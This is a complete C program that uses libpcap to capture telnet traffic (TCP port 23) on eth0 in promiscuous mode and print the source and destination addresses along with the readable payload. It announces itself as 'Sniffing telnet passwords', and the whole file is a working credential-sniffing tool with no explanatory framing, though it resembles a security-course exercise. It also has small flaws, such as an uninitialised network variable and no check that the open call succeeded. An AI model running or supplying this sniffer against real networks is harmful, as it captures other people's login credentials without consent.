#include <pcap.h>
#include <stdio.h>
#include <stdlib.h>
#include <arpa/inet.h>

struct ethheader {
    u_char  ether_dhost[6];
    u_char  ether_shost[6];
    u_short ether_type;
};

struct ipheader {
    unsigned char      iph_ihl:4, iph_ver:4;
    unsigned char      iph_tos;
    unsigned short int iph_len;
    unsigned short int iph_ident;
    unsigned short int iph_flag:3, iph_offset:13;
    unsigned char      iph_ttl;
    unsigned char      iph_protocol;
    unsigned short int iph_chksum;
    struct in_addr     iph_sourceip;
    struct in_addr     iph_destip;
};

struct tcpheader {
    u_short tcp_sport;
    u_short tcp_dport;
    u_int   tcp_seq;
    u_int   tcp_ack;
    u_char  tcp_offx2;
    u_char  tcp_flags;
    u_short tcp_win;
    u_short tcp_sum;
    u_short tcp_urp;
};

void got_packet(u_char *args, const struct pcap_pkthdr *header, const u_char *packet) {
    struct ethheader *eth = (struct ethheader *)packet;
    if (ntohs(eth->ether_type) == 0x0800) {
        struct ipheader *ip = (struct ipheader *)(packet + sizeof(struct ethheader));
        struct tcpheader *tcp = (struct tcpheader *)(packet + sizeof(struct ethheader) + (ip->iph_ihl * 4));
        int tcp_header_len = ((tcp->tcp_offx2 >> 4) & 0x0f) * 4;
        const u_char *payload = (u_char *)(packet + sizeof(struct ethheader) + (ip->iph_ihl * 4) + tcp_header_len);
        int payload_len = ntohs(ip->iph_len) - (ip->iph_ihl * 4) - tcp_header_len;

        if (payload_len > 0) {
            printf("Src: %s -> Dst: %s | Data: ", inet_ntoa(ip->iph_sourceip), inet_ntoa(ip->iph_destip));
            for (int i = 0; i < payload_len; i++) {
                if (payload[i] >= 32 && payload[i] < 127)
                    printf("%c", payload[i]);
                else
                    printf(".");
            }
            printf("\n");
        }
    }
}

int main() {
    pcap_t *handle;
    char errbuf[PCAP_ERRBUF_SIZE];
    struct bpf_program fp;
    char filter_exp[] = "tcp and dst port 23";
    bpf_u_int32 net;

    handle = pcap_open_live("eth0", BUFSIZ, 1, 1000, errbuf);
    pcap_compile(handle, &fp, filter_exp, 0, net);
    if (pcap_setfilter(handle, &fp) != 0) {
        pcap_perror(handle, "Error:");
        exit(EXIT_FAILURE);
    }

    printf("Sniffing telnet passwords...\n");
    pcap_loop(handle, -1, got_packet, NULL);
    pcap_close(handle);
    return 0;
}
